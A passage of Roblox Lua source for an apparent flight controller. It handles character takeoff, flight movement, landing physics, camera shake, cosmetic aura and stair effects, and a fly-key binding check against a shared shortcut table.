						runtime.spiralDir = (math.random() < 0.5) and -1 or 1
					end
				end
			else
				runtime.spiralProgress = runtime.spiralProgress + U / flightConfig.SPIRAL_DURATION
				if runtime.spiralProgress >= 1 then
					runtime.spiralProgress = -1
					runtime.rollCooldownUntil = e + flightConfig.ROLL_COOLDOWN
					runtime.nextSpiralAt = (e + flightConfig.SPIRAL_MIN_GAP)
						+ math.random() * (flightConfig.SPIRAL_MAX_GAP - flightConfig.SPIRAL_MIN_GAP)
				end
			end
			local P = 0
			if runtime.spiralProgress >= 0 then
				local U = runtime.spiralProgress
				P = ((runtime.spiralDir * math.pi) * 2) * ((U * U) * (3 - 2 * U))
			end
			return CFrame.Angles(0, -runtime.lean * flightConfig.BOOST_TURN_YAW, 0)
				* CFrame.Angles(0, 0, (-runtime.lean * flightConfig.BOOST_BANK_ROLL + H) + P)
		end
		function runtime.bodyShakeCF()
			if not b or not b.Parent then
				return CFrame.identity
			end
			local C = (
				math.rad(flightConfig.BODY_SHAKE_MAX)
					* math.clamp((b.Velocity.Magnitude - 100) / 500, 0, 1) ^ 1.5
			) * (flightState.bodyShake or 1)
			if C <= 0 then
				return CFrame.identity
			end
			local J = runtime.flyT or 0
			return CFrame.Angles(
				C * FlyController.noiseVal(J, 14, 11),
				(C * 0.6) * FlyController.noiseVal(J, 11, 37),
				C * FlyController.noiseVal(J, 17, 73)
			)
		end
		function runtime.landShake(C)
			if not C or C <= 2 then
				return
			end
			local J = math.clamp(
				C * flightConfig.LAND_SHAKE_PER_STUD,
				flightConfig.LAND_SHAKE_MIN,
				flightConfig.LAND_SHAKE_MAX
			) * flightState.boostShakeIntensity
			cameraShakeState.trauma = math.min(cameraShakeState.trauma + J, flightConfig.LAND_SHAKE_MAX)
			cameraShakeState.shakeUntil = (os.clock() + 0.4) + J * 0.8
			FlyController.startShakeLoop()
		end
		function runtime.watchTouchdown()
			if not rootPart or not humanoid then
				return
			end
			local U = rootPart.Position.Y
			local C = os.clock()
			local E
			E = RunService.Heartbeat:Connect(function()
				if
					runtime.killed
					or flightState.flying
					or not humanoid
					or not humanoid.Parent
					or humanoid.Health <= 0
					or not rootPart
					or not rootPart.Parent
					or os.clock() - C > 15
				then
					E:Disconnect()
					return
				end
				U = math.max(U, rootPart.Position.Y)
				if humanoid.FloorMaterial ~= Enum.Material.Air then
					E:Disconnect()
					runtime.landShake(U - rootPart.Position.Y)
				end
			end)
		end
		function FlyController.stopSubaruAura()
			local aura = runtime.subaruAura
			runtime.subaruAura = nil
			if not aura then
				return
			end
			if aura.highlight then
				pcall(function()
					aura.highlight:Destroy()
				end)
			end
			if aura.light then
				pcall(function()
					aura.light:Destroy()
				end)
			end
		end
		function FlyController.updateSubaruAura()
			local active = flightState.flying
				and flightState.vfxEnabled
				and FlyController.isSubaruBoostActive()
				and not runtime.killed
				and character
				and rootPart
				and rootPart.Parent
			if not active then
				FlyController.stopSubaruAura()
				FlyController.clearSubaruStairs()
				return
			end

			if runtime.subaruAura and runtime.subaruAura.character == character then
				return
			end
			FlyController.stopSubaruAura()
			FlyController.clearSubaruStairs()

			local highlight = Instance.new("Highlight")
			highlight.Name = "HPXSubaruFlightAura"
			highlight.Adornee = character
			highlight.FillColor = Color3.fromRGB(0, 255, 100)
			highlight.FillTransparency = 0.9
			highlight.OutlineColor = Color3.fromRGB(0, 255, 100)
			highlight.OutlineTransparency = 0.04
			highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
			highlight.Parent = character

			local light = Instance.new("PointLight")
			light.Name = "HPXSubaruFlightAuraLight"
			light.Color = Color3.fromRGB(0, 255, 100)
			light.Brightness = 0.8
			light.Range = 7
			light.Shadows = false
			light.Parent = rootPart

			runtime.subaruAura = {
				character = character,
				highlight = highlight,
				light = light,
			}
		end
		function FlyController.clearSubaruStairs()
			local stairs = runtime.subaruStairs
			runtime.subaruStairs = nil
			if not stairs then
				return
			end
			for _, entry in ipairs(stairs) do
				if entry.aura then
					pcall(function() entry.aura:Destroy() end)
				end
				if entry.step then
					pcall(function() entry.step:Destroy() end)
				end
			end
		end
		function FlyController.updateSubaruStairs()
			if not flightState.flying
				or not flightState.vfxEnabled
				or not FlyController.isSubaruBoostActive()
				or not rootPart
				or not rootPart.Parent then
				FlyController.clearSubaruStairs()
				return
			end

			local leftFoot = character and character:FindFirstChild("LeftFoot")
			local rightFoot = character and character:FindFirstChild("RightFoot")
			local feetPosition
			if leftFoot and rightFoot and leftFoot:IsA("BasePart") and rightFoot:IsA("BasePart") then
				feetPosition = (leftFoot.Position + rightFoot.Position) * 0.5
			elseif leftFoot and leftFoot:IsA("BasePart") then
				feetPosition = leftFoot.Position
			elseif rightFoot and rightFoot:IsA("BasePart") then
				feetPosition = rightFoot.Position
			else
				local footOffset = (humanoid and humanoid.HipHeight or 2) + rootPart.Size.Y * 0.5 + 0.4
				feetPosition = rootPart.Position - Vector3.new(0, footOffset, 0)
			end

			local direction = runtime.baseVel or rootPart.AssemblyLinearVelocity
			if direction.Magnitude < 3 then
				direction = rootPart.CFrame.LookVector
			end
			local forward = Vector3.new(direction.X, 0, direction.Z)
			if forward.Magnitude < 0.1 then
				forward = Vector3.new(0, 0, -1)
			else
				forward = forward.Unit
			end

			local stepCount = 10
			local stepSpacing = 1.35
			local stepRise = 0.38
			local trackLength = stepCount * stepSpacing
			local travel = (runtime.flyT * (stepSpacing / 0.2)) % trackLength
			local stepBlack = Color3.fromRGB(8, 8, 12)
			local stepGreen = Color3.fromRGB(0, 255, 100)
			local stairs = runtime.subaruStairs
			if not stairs then
				stairs = {}
				runtime.subaruStairs = stairs
			end

			for index = 1, stepCount do
				local entry = stairs[index]
				if not entry or not entry.aura or not entry.step or not entry.aura.Parent or not entry.step.Parent then
					if entry then
						if entry.aura then entry.aura:Destroy() end
						if entry.step then entry.step:Destroy() end
					end
					local aura = Instance.new("Part")
					aura.Name = "HPXSubaruFlightStepAura"
					aura.Size = Vector3.new(2.3, 0.1, 1.35)
					aura.Anchored = true
					aura.CanCollide = false
					aura.CanTouch = false
					aura.CanQuery = false
					aura.CastShadow = false
					aura.Material = Enum.Material.Neon
					aura.Color = Color3.fromRGB(0, 255, 100)
					aura.Transparency = 0.12
					aura.Parent = workspace

					local step = Instance.new("Part")
					step.Name = "HPXSubaruFlightStep"
					step.Size = Vector3.new(2.1, 0.28, 1.15)
					step.Anchored = true
					step.CanCollide = false
					step.CanTouch = false
					step.CanQuery = false
					step.CastShadow = false
					step.Material = Enum.Material.SmoothPlastic
					step.Color = Color3.fromRGB(8, 8, 12)
					step.Transparency = 0.02
					step.Parent = workspace

					local outline = Instance.new("Highlight")
					outline.Name = "HPXSubaruFlightStepOutline"
					outline.Adornee = step
					outline.FillTransparency = 1
					outline.OutlineColor = Color3.fromRGB(0, 255, 100)
					outline.OutlineTransparency = 0.02
					outline.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
					outline.Parent = step

					entry = { aura = aura, step = step, outline = outline }
					stairs[index] = entry
				end
				if not entry.outline or not entry.outline.Parent then
					entry.outline = entry.step:FindFirstChildOfClass("Highlight")
				end

				local distance = (((index - 1) * stepSpacing + travel) % trackLength) - (trackLength * 0.5)
				local height = (distance / stepSpacing) * stepRise
				local position = feetPosition + forward * distance + Vector3.new(0, height - 0.2, 0)
				local frame = CFrame.lookAt(position, position + forward)
				entry.aura.CFrame = frame * CFrame.new(0, -0.13, 0)
				entry.step.CFrame = frame * CFrame.new(0, 0.035, 0)

				local fade = math.clamp((math.abs(distance) - (trackLength * 0.5 - stepSpacing)) / stepSpacing, 0, 1)
				local greenFade = math.clamp((fade - 0.12) / 0.88, 0, 1)
				entry.aura.Transparency = 0.48 + fade * 0.52
				entry.step.Color = stepBlack:Lerp(stepGreen, greenFade)
				entry.step.Transparency = 0.02 + fade * 0.98
				if entry.outline and entry.outline.Parent then
					entry.outline.OutlineTransparency = 0.12 + fade * 0.88
				end
			end

			for index = #stairs, stepCount + 1, -1 do
				local entry = stairs[index]
				if entry then
					if entry.aura then entry.aura:Destroy() end
					if entry.step then entry.step:Destroy() end
				end
				stairs[index] = nil
			end
		end
		local gg = 0
		function FlyController.startFlightLoop()
			runtime.resetFlightExtras()
			local C = RunService.RenderStepped:Connect(function(C)
				if not flightState.flying or not rootPart or not rootPart.Parent then
					return
				end
				if not b or not I then
					return
				end
				runtime.flyT = runtime.flyT + C
				FlyController.updateSubaruAura()
				pcall(FlyController.updateSubaruFlightEffects)
				local J = workspace.CurrentCamera
				local E = J.CFrame
				local N, inputStrength = FlyController.getMovementInput(E)
				local A = N.Magnitude > 0.01
				if flightState.wasMoving and not A then
					if flightState.boostLevel > 0 then
						flightState.isCharging = false
						flightState.speedScale = 1
						FlyController.setBoost(0)
					elseif flightState.boostLevel == 0 then
						if not g.active or not g.active.IsPlaying then
							FlyController.playCurrentIdle()
						end
					end
				end
				flightState.wasMoving = A
				local o = Vector3.zero
				if A then
					o = E:VectorToWorldSpace(N.Unit) * FlyController.currentSpeed() * runtime.speedFluct() * inputStrength
				end
				local t = 5.5 - (flightState.driftAmount * 4.7)
				runtime.baseVel = runtime.baseVel:Lerp(o, math.min(C * t, 1))
				b.Velocity = runtime.flightVelocityExtras(C, A)
				FlyController.updateSubaruStairs()
				local L = 0
				if flightState.boostLevel == 0 and not flightState.isCharging then
					if N.Z > 0.01 then
						L = 2
					elseif math.abs(N.Z) <= 0.01 and math.abs(N.X) > 0.01 then
						L = math.sign(N.X)
					end
				end
				FlyController.updateTilt(L)
				local X = CFrame.lookAt(rootPart.Position, rootPart.Position + E.LookVector, E.UpVector)
				if flightState.boostLevel >= 3 then
					X = X * CFrame.Angles(math.rad(-15), 0, 0)
				end
				if g.lastTiltDir == -1 then
					X = X * CFrame.Angles(0, 0, math.rad(flightConfig.TILT_GYRO_ANGLE))
				elseif g.lastTiltDir == 1 then
					X = X * CFrame.Angles(0, 0, math.rad(-flightConfig.TILT_GYRO_ANGLE))
				elseif g.lastTiltDir == 2 then
					X = X * CFrame.Angles(math.rad(flightConfig.BACK_TILT_ANGLE), 0, 0)
				end
				X = X * runtime.boostOrientation(C, A, N.X, E)
				runtime.baseCF = ((runtime.baseCF or I.CFrame)):Lerp(X, math.min(C * 4.5, 1))
				I.CFrame = runtime.baseCF * runtime.bodyShakeCF()
				FlyController.updateFOV(C)
				FlyController.blockDefaultAnims()
			end)
			x[#x + 1] = C
		end
		function FlyController.spawnLandingEffect(U)
			if not flightState.vfxEnabled then
				return
			end
			local C = RaycastParams.new()
			C.FilterDescendantsInstances = { character }
			C.FilterType = Enum.RaycastFilterType.Exclude
			C.RespectCanCollide = true
			local J = workspace:Raycast(rootPart.Position, Vector3.new(0, -10, 0), C)
			if not J then
				return
			end
			local E = J.Position
			local A = J.Normal
			local o = A.Unit
			local t = math.abs(o:Dot(Vector3.new(1, 0, 0))) < 0.9 and Vector3.new(1, 0, 0) or Vector3.new(0, 0, 1)
			local L = (o:Cross(t)).Unit
			local X = (L:Cross(o)).Unit
			local l = CFrame.fromMatrix(E, L, o, -X)
			local e = l * CFrame.Angles(0, 0, math.rad(90))
			local P = Instance.new("Part")
			P.Anchored = true
			P.CanCollide = false
			P.CanQuery = false
			P.CastShadow = false
			P.Shape = Enum.PartType.Cylinder
			P.Size = Vector3.new(0.25, 2, 2)
			P.CFrame = CFrame.new(E + o * 0.05) * (e - e.Position)
			P.Material = Enum.Material.Neon
			P.Color = Color3.fromRGB(220, 225, 235)
			P.Transparency = 0.1
			P.Parent = workspace
			local u = math.clamp(U / 20, 6, 20);
			(TweenService:Create(
				P,
				TweenInfo.new(0.5, Enum.EasingStyle.Quart, Enum.EasingDirection.Out),
				{ Size = Vector3.new(0.1, u, u), Transparency = 1 }
				)):Play()
			task.delay(0.55, function()
				pcall(function()
					P:Destroy()
				end)
			end)
		end
		function FlyController.doLanding(C)
			local E = FlyController.findGroundY()
			local N = E and (rootPart.Position.Y - E) or math.huge
			if not E or N > 50 then
				FlyController.destroyPhysics()
				humanoid.PlatformStand = false
				humanoid.AutoRotate = true
				FlyController.cleanupIdlePlayback()
				if C then
					C()
				end
				runtime.watchTouchdown()
				return
			end
			local A = {}
			for U, C in ipairs(character:GetDescendants()) do
				if C:IsA("BasePart") and C.CanCollide then
					A[#A + 1] = C
					pcall(function()
						C.CanCollide = false
					end)
				end
			end
			local function o()
				for U, C in ipairs(A) do
					pcall(function()
						if C.Parent then
							C.CanCollide = true
						end
					end)
				end
				A = {}
			end
			local t = nil
			if I then
				local U = I.CFrame.LookVector
				local C = Vector3.new(U.X, 0, U.Z)
				if C.Magnitude > 0.01 then
					t = CFrame.new(Vector3.zero, C.Unit)
				end
			end
			if not t then
				local U = rootPart.CFrame.LookVector
				local C = Vector3.new(U.X, 0, U.Z)
				if C.Magnitude < 0.01 then
					C = Vector3.new(0, 0, -1)
				end
				t = CFrame.new(Vector3.zero, C.Unit)
			end
			FlyController.destroyPhysics()
			humanoid.WalkSpeed = 0
			humanoid.JumpPower = 0
			humanoid.PlatformStand = true
			humanoid.AutoRotate = false
			local L = Instance.new("BodyVelocity")
			L.Name = "IFlyLandBV"
			L.MaxForce = Vector3.new(9000000000, 9000000000, 9000000000)
			L.Velocity = Vector3.zero
			L.Parent = rootPart
			local X = Instance.new("BodyGyro")
			X.Name = "IFlyLandGyro"
			X.MaxTorque = Vector3.new(9000000000, 9000000000, 9000000000)
			X.P = 50000
			X.D = 1000
			X.CFrame = CFrame.new(rootPart.Position) * t
			X.Parent = rootPart
			local P = false
			local u = FlyController.getFootY() or rootPart.Position.Y - 3
			local D
			D = RunService.Heartbeat:Connect(function()
				if P then
					return
				end
				if not rootPart or not rootPart.Parent then
					D:Disconnect()
					o()
					return
				end
				X.CFrame = CFrame.new(rootPart.Position) * t
				local J = FlyController.getFootY() or rootPart.Position.Y - 3
				local N = math.max(J, u) + 1
				local A = FlyController.findGroundY(nil, N)
				if A then
					E = A
				end
				u = J
				local H = J
				local e = H - E
				if e <= flightConfig.LAND_FOOT_THRESHOLD then
					P = true
					D:Disconnect()
					o()
					local J = math.abs(L.Velocity.Y)
					local N = Vector3.new(rootPart.Position.X, E + (rootPart.Position.Y - H), rootPart.Position.Z)
					rootPart.CFrame = CFrame.new(N) * t
					rootPart.AssemblyLinearVelocity = Vector3.zero
					rootPart.AssemblyAngularVelocity = Vector3.zero
					L:Destroy()
					X:Destroy()
					FlyController.spawnLandingEffect(J)
					runtime.landShake((runtime.unflyTopY or rootPart.Position.Y) - rootPart.Position.Y)
					FlyController.cleanupIdlePlayback()
					if C then
						C()
					end
					return
				end
				local B
				if e > flightConfig.LAND_FAST_THRESHOLD then
					B = math.min(
						flightConfig.LAND_MAX_SPEED
							+ (e - flightConfig.LAND_FAST_THRESHOLD) * flightConfig.LAND_HEIGHT_SCALE,
						500
					)
				elseif e > flightConfig.LAND_SLOW_THRESHOLD then
					local U = (e - flightConfig.LAND_SLOW_THRESHOLD)
						/ (flightConfig.LAND_FAST_THRESHOLD - flightConfig.LAND_SLOW_THRESHOLD)
					B = flightConfig.LAND_SLOW_SPEED
						+ ((flightConfig.LAND_MAX_SPEED - flightConfig.LAND_SLOW_SPEED) * U) * U
				else
					B = flightConfig.LAND_SLOW_SPEED
				end
				L.Velocity = Vector3.new(0, -B, 0)
			end)
		end
		function FlyController.spawnGroundEffect()
			if not flightState.vfxEnabled then
				return
			end
			local U = RaycastParams.new()
			U.FilterDescendantsInstances = { character }
			U.FilterType = Enum.RaycastFilterType.Exclude
			local C = workspace:Raycast(rootPart.Position, Vector3.new(0, -50, 0), U)
			if not C then
				return
			end
			local J = C.Position
			local E = C.Normal
			local A = E.Unit
			local o = math.abs(A:Dot(Vector3.new(1, 0, 0))) < 0.9 and Vector3.new(1, 0, 0) or Vector3.new(0, 0, 1)
			local t = (A:Cross(o)).Unit
			local L = (t:Cross(A)).Unit
			local X = CFrame.fromMatrix(J, t, A, -L)
			local l = X * CFrame.Angles(0, 0, math.rad(90))
			local function e(U, C, E, o, t, L, X)
				task.delay(X, function()
					local X = Instance.new("Part")
					X.Name = "IFlyRing"
					X.Anchored = true
					X.CanCollide = false
					X.CanQuery = false
					X.CastShadow = false
					X.Shape = Enum.PartType.Cylinder
					X.Size = Vector3.new(E, U, U)
					X.CFrame = CFrame.new(J + A * 0.05) * (l - l.Position)
					X.Material = Enum.Material.Neon
					X.Color = t
					X.Transparency = L
					X.Parent = workspace;
					(TweenService:Create(
						X,
						TweenInfo.new(o, Enum.EasingStyle.Quart, Enum.EasingDirection.Out),
						{ Size = Vector3.new(E * 0.3, C, C), Transparency = 1 }
						)):Play()
					task.delay(o + 0.05, function()
						pcall(function()
							X:Destroy()
						end)
					end)
				end)
			end
			e(4, 18, 0.28, 0.7, Color3.fromRGB(225, 230, 240), 0.15, 0)
			e(3, 12, 0.2, 0.55, Color3.fromRGB(210, 218, 235), 0.2, 0.07)
			e(2, 7, 0.14, 0.4, Color3.fromRGB(245, 248, 255), 0.1, 0.14)
			local P = Instance.new("Part")
			P.Name = "IFlyDisc"
			P.Anchored = true
			P.CanCollide = false
			P.CanQuery = false
			P.CastShadow = false
			P.Shape = Enum.PartType.Cylinder
			P.Size = Vector3.new(0.08, 3, 3)
			P.CFrame = CFrame.new(J + A * 0.03) * (l - l.Position)
			P.Material = Enum.Material.Neon
			P.Color = Color3.fromRGB(240, 243, 250)
			P.Transparency = 0.3
			P.Parent = workspace;
			(TweenService:Create(
				P,
				TweenInfo.new(0.25, Enum.EasingStyle.Quint, Enum.EasingDirection.Out),
				{ Size = Vector3.new(0.05, 10, 10), Transparency = 1 }
				)):Play()
			task.delay(0.3, function()
				pcall(function()
					P:Destroy()
				end)
			end)
			local u = 12
			local D = 1.2
			for C = 1, u, 1 do
				local A = ((C / u) * math.pi) * 2
				local o = math.cos(A) * D
				local t = math.sin(A) * D
				local L = Vector3.new(J.X + o, J.Y + 3, J.Z + t)
				local X = workspace:Raycast(L, Vector3.new(0, -8, 0), U)
				local l = X and X.Position.Y or J.Y
				local H = X and X.Normal or E
				local e = Instance.new("Part")
				e.Name = "IFlyShard"
				e.Anchored = false
				e.CanCollide = false
				e.CanQuery = false
				e.CastShadow = false
				local O = (C % 3 == 0)
				e.Size = O
					and Vector3.new(
						math.random(8, 16) / 100,
						math.random(25, 55) / 100,
						math.random(8, 16) / 100
					)
					or Vector3.new(
						math.random(12, 28) / 100,
						math.random(10, 20) / 100,
						math.random(12, 28) / 100
					)
				local P = H.Unit
				local B = math.abs(P:Dot(Vector3.new(1, 0, 0))) < 0.9 and Vector3.new(1, 0, 0)
					or Vector3.new(0, 0, 1)
				local Z = (P:Cross(B)).Unit
				local F = (Z:Cross(P)).Unit
				local v = CFrame.Angles(
					math.rad(math.random(-25, 25)),
					math.rad(math.random(0, 360)),
					math.rad(math.random(-25, 25))
				)
				e.CFrame = CFrame.fromMatrix(Vector3.new(J.X + o, l, J.Z + t), Z, P, -F) * v
				if X and X.Instance then
					local U = X.Instance
					if U:IsA("BasePart") then
						e.Material = U.Material
						local C, J, E = U.Color.R, U.Color.G, U.Color.B
						e.Color = Color3.new(math.min(C * 1.15, 1), math.min(J * 1.15, 1), math.min(E * 1.15, 1))
					else
						e.Material = Enum.Material.SmoothPlastic
						e.Color = Color3.fromRGB(170, 175, 185)
					end
				else
					e.Material = Enum.Material.SmoothPlastic
					e.Color = Color3.fromRGB(170, 175, 185)
				end
				e.Parent = workspace
				local q = (Vector3.new(o, 0, t)).Unit
				local h = O and math.random(8, 16) or math.random(4, 10)
				e.AssemblyLinearVelocity = q * math.random(6, 16) + Vector3.new(0, h, 0)
				e.AssemblyAngularVelocity =
					Vector3.new(math.random(-10, 10), math.random(-10, 10), math.random(-10, 10))
				task.spawn(function()
					task.wait(math.random(20, 45) / 100)
					if not e or not e.Parent then
						return
					end
					(TweenService:Create(e, TweenInfo.new(0.4, Enum.EasingStyle.Linear), { Transparency = 1 })):Play()
					task.wait(0.45)
					pcall(function()
						e:Destroy()
					end)
				end)
			end
			local B = Instance.new("Part")
			B.Anchored = true
			B.CanCollide = false
			B.CanQuery = false
			B.CastShadow = false
			B.Size = Vector3.new(1, 1, 1)
			B.CFrame = CFrame.new(J + E * 0.3)
			B.Transparency = 1
			B.Parent = workspace
			local Z = Instance.new("ParticleEmitter")
			Z.Texture = "rbxasset://textures/particles/smoke_main.dds"
			Z.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, Color3.fromRGB(220, 220, 225)),
				ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 255, 255)),
			})
			Z.LightEmission = 0.6
			Z.LightInfluence = 0.3
			Z.Size = NumberSequence.new({ NumberSequenceKeypoint.new(0, 2), NumberSequenceKeypoint.new(1, 0) })
			Z.Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 0.1),
				NumberSequenceKeypoint.new(0.5, 0.5),
				NumberSequenceKeypoint.new(1, 1),
			})
			Z.Speed = NumberRange.new(4, 12)
			Z.SpreadAngle = Vector2.new(55, 55)
			Z.Lifetime = NumberRange.new(0.5, 1.1)
			Z.Rate = 0
			Z.RotSpeed = NumberRange.new(-90, 90)
			Z.Rotation = NumberRange.new(0, 360)
			Z.Parent = B
			Z:Emit(30)
			task.delay(1.5, function()
				pcall(function()
					B:Destroy()
				end)
			end)
		end
		local Rg = 0.9
		function FlyController.doTakeoff(C)
			if runtime.killed then return end
			if not isMainFlyButtonEnabled() then
				flightState.takingOff = false
				FlyController.exitFirstPerson()
				return
			end
			flightState.transitioning = true
			humanoid.WalkSpeed = 0
			humanoid.JumpPower = 0
			humanoid.PlatformStand = true
			humanoid.AutoRotate = false
			FlyController.blockHumanoidStates()
			movementKeys.F = 0
			movementKeys.B = 0
			movementKeys.L = 0
			movementKeys.R = 0
			movementKeys.U = 0
			movementKeys.D = 0
			FlyController.zeroVelocity()
			local E = F[s] or F.Homelander
			local A, o = rootPart.Position.X, rootPart.Position.Z
			local t, L, X = rootPart.CFrame:ToEulerAnglesYXZ()
			local l = Instance.new("BodyPosition")
			l.Name = "IFlyTakeoffPin"
			l.MaxForce = Vector3.new(9000000000, 9000000000, 9000000000)
			l.Position = rootPart.Position
			l.P = 50000
			l.D = 1000
			l.Parent = rootPart
			local H = Instance.new("BodyGyro")
			H.Name = "IFlyTakeoffRotPin"
			H.MaxTorque = Vector3.new(9000000000, 9000000000, 9000000000)
			H.P = 50000
			H.D = 1000
			H.CFrame = CFrame.Angles(0, L, 0)
			H.Parent = rootPart
			local P = math.max(E.LiftStart - 0.1, 0)
			task.delay(P, function()
				if rootPart and rootPart.Parent then
					FlyController.spawnGroundEffect()
				end
			end)
			task.delay(P, function()
				if not flightState.sfxEnabled then
					return
				end
				local C = FlyController.makeSoundLocal("rbxassetid://91992256988574", false, 0)
				C:Play();
				(TweenService:Create(
					C,
					TweenInfo.new(0.12, Enum.EasingStyle.Linear),
					{ Volume = FlyController.sfxVol(0.45) }
					)):Play()
				task.delay(0.8, function()
					pcall(function()
						(TweenService:Create(
							C,
							TweenInfo.new(2, Enum.EasingStyle.Quint, Enum.EasingDirection.In),
							{ Volume = 0 }
							)):Play()
						task.delay(2.1, function()
							pcall(function()
								C:Stop()
								C:Destroy()
							end)
						end)
					end)
				end)
			end)
			local u = FlyController.loadAnim(E.AnimationId)
			u.Looped = false
			u.Priority = Enum.AnimationPriority.Action4
			u:Play(Cg, 1, 1)
			local D = rootPart.Position.Y
			local B = D + 7
			local Z = 0
			local v = math.max(E.LiftEnd - E.LiftStart, 0.05)
			local q = false
			local h = false
			task.delay(E.LiftStart, function()
				q = true
			end)
			local W = rootPart.Position
			local c = RunService.Heartbeat:Connect(function(C)
				if not rootPart or not rootPart.Parent then
					return
				end
				W = rootPart.Position
				if q then
					Z = math.min(Z + C, v)
					local J = Z / v
					local N = 1 - (1 - J) ^ 3
					local t = D + (B - D) * N
					l.Position = Vector3.new(A, t, o)
					if E.BlendToIdle and not h then
						h = true
						flightState.flying = true
						FlyController.fadeOutAndDestroy(u, v)
						FlyController.playCurrentIdle()
					end
				else
					l.Position = Vector3.new(A, W.Y, o)
				end
			end)
			task.wait(E.LiftEnd)
			c:Disconnect()
			l:Destroy()
			H:Destroy()
			if not E.BlendToIdle then
				FlyController.fadeOutAndDestroy(u, Rg)
			end
			local f, d, y = rootPart.CFrame:ToEulerAnglesYXZ()
			rootPart.CFrame = CFrame.new(W) * CFrame.Angles(0, d, 0)
			flightState.transitioning = false
			if C then
				C(E.BlendToIdle)
			end
		end
		function FlyController.activateFlight(C)
			if runtime.killed then return end
			if not isMainFlyButtonEnabled() then
				flightState.flying = false
				flightState.takingOff = false
				flightState.transitioning = false
				FlyController.cleanupIdlePlayback()
				FlyController.exitFirstPerson()
				FlyController.restoreHumanoidStates()
				humanoid.PlatformStand = false
				humanoid.AutoRotate = true
				humanoid.WalkSpeed = 16
				humanoid.JumpPower = 50
				return
			end
			flightState.flying = true
			FlyController.updateGear5Aura()
			flightState.takingOff = false
			FlyController.updateBoostLevel(0)
			flightState.speedScale = 1
			flightState.wasMoving = false
			flightState.isCharging = false
			flightState.currentFOV = flightConfig.FOV_BASE
			flightState.idlePendingRefly = false
			if rg and rg.refreshIdlesList then
				pcall(function()
					rg.refreshIdlesList(false)
				end)
			end
			movementKeys.F = 0
			movementKeys.B = 0
			movementKeys.L = 0
			movementKeys.R = 0
			movementKeys.U = 0
			movementKeys.D = 0
			humanoid.PlatformStand = true
			humanoid.AutoRotate = false
			FlyController.blockHumanoidStates()
			FlyController.createPhysics()
			workspace.CurrentCamera.FieldOfView = flightConfig.FOV_BASE
			if C == "skip" then
			elseif C == "airborne" then
				FlyController.playCurrentIdle(1.25)
			elseif C == "takeoff" then
				FlyController.playCurrentIdle(Rg)
			else
				FlyController.playCurrentIdle()
			end
			FlyController.startFlightLoop()
			FlyController.startSpeedLinesLoop()
			FlyController.startShakeLoop()
			FlyController.startFpShakeLoop()
			FlyController.startCrashWatcher()
			FlyController.startWallImpactWatcher()
			FlyController.startMotionBlurLoop()
			FlyController.startSoundLoop()
			runtime.startFootTracker()
			if flightState.fpWanted and not flightState.isFirstPerson then
				FlyController.enterFirstPerson()
			end
		end
		function FlyController.startFlight()
			if not isMainFlyButtonEnabled() then
				return
			end
			if flightState.flying or flightState.transitioning then
				return
			end
			if zg.locked or Sg.locked then
				FlyController.notify("Can't Fly", "Recovering from impact\226\128\166", yg, "error", 1.5)
				return
			end
			if not flightState.takeoffsEnabled then
				FlyController.activateFlight()
				return
			end
			local C = FlyController.findGroundY(true)
			local J = FlyController.getFootY(true)
			local E = (not C) or (J and (J - C) > 4)
			if E then
				FlyController.activateFlight("airborne")
			else
				flightState.takingOff = true
				if flightState.fpWanted and not flightState.isFirstPerson then
					FlyController.enterFirstPerson()
				end
				task.spawn(function()
					FlyController.doTakeoff(function(C)
						FlyController.activateFlight(C and "skip" or "takeoff")
					end)
				end)
			end
		end
		function FlyController.stopFlight()
			if not flightState.flying or flightState.transitioning then
				return
			end
			if flightState.boostLevel > 0 and startup.enabled then
				return
			end
			flightState.flying = false
			FlyController.stopGear5Aura()
			FlyController.stopSubaruAura()
			FlyController.clearSubaruStairs()
			flightState.transitioning = true
			FlyController.updateBoostLevel(0)
			flightState.speedScale = 1
			flightState.wasMoving = false
			flightState.isCharging = false
			flightState.idlePendingRefly = false
			if rg and rg.refreshIdlesList then
				pcall(function()
					rg.refreshIdlesList(false)
				end)
			end
			movementKeys.F = 0
			movementKeys.B = 0
			movementKeys.L = 0
			movementKeys.R = 0
			movementKeys.U = 0
			movementKeys.D = 0
			FlyController.clearTilt()
			for U = #x, 1, -1 do
				pcall(function()
					x[U]:Disconnect()
				end)
				table.remove(x, U)
			end
			if flightState.isFirstPerson then
				FlyController.exitFirstPerson()
			end
			if b then
				b.Velocity = Vector3.zero
			end
			if I then
				I.MaxTorque = Vector3.zero
			end
			FlyController.stopSpeedLines()
			FlyController.stopShake()
			FlyController.stopFpShakeLoop()
			FlyController.stopMotionBlur()
			FlyController.stopSounds()
			FlyController.destroyFlash()
			FlyController.stopCrashWatcher()
			Kg()
			runtime.unflyTopY = rootPart.Position.Y
			local function C()
				humanoid.WalkSpeed = 16
				humanoid.JumpPower = 50
				humanoid.PlatformStand = false
				humanoid.AutoRotate = true
				FlyController.restoreHumanoidStates()
				FlyController.resetFOV(0.8)
				flightState.transitioning = false
				runtime.stopFootTracker()
			end
			if flightState.smoothLandingsEnabled then
				FlyController.doLanding(C)
			else
				FlyController.destroyPhysics()
				FlyController.cleanupIdlePlayback()
				C()
				runtime.watchTouchdown()
			end
		end
		local hpxFlyOwner = "Fly"
		if type(_G.HPX_Atalhos) ~= "table" then
			_G.HPX_Atalhos = {}
		end
		local hpxShortcutMap = _G.HPX_Atalhos
		local function isPanelFlyKeyValid(keyCode)
			if not keyCode or keyCode == Enum.KeyCode.Unknown then
				return false
			end
			local name = keyCode.Name
			if #name ~= 1 then
				return false
			end
			local byte = string.byte(name)
			return (byte >= 48 and byte <= 57) or (byte >= 65 and byte <= 90)
		end
		function runtime.canUsePanelFlyKey(keyCode)
			if not keyCode then
				return true
			end
			if not isPanelFlyKeyValid(keyCode) then
				return false
			end
			if keyCode == flightConfig.KEY_MENU then
				return false
			end
			if keyCode == startup.key then
				return false
			end
			local owner = hpxShortcutMap[keyCode.Name]
			return not owner or owner == hpxFlyOwner
		end
		local function updatePanelFlyKeyText()
			if rg.buttons and rg.buttons.fly then
				rg.buttons.fly.Text = FlyController.prettyKeyName(flightConfig.KEY_TOGGLE)
			end
		end
		function runtime.syncPanelFlyKey()
			local keyCode = flightConfig.KEY_TOGGLE
			if keyCode and not runtime.canUsePanelFlyKey(keyCode) then
				keyCode = nil
				flightConfig.KEY_TOGGLE = nil
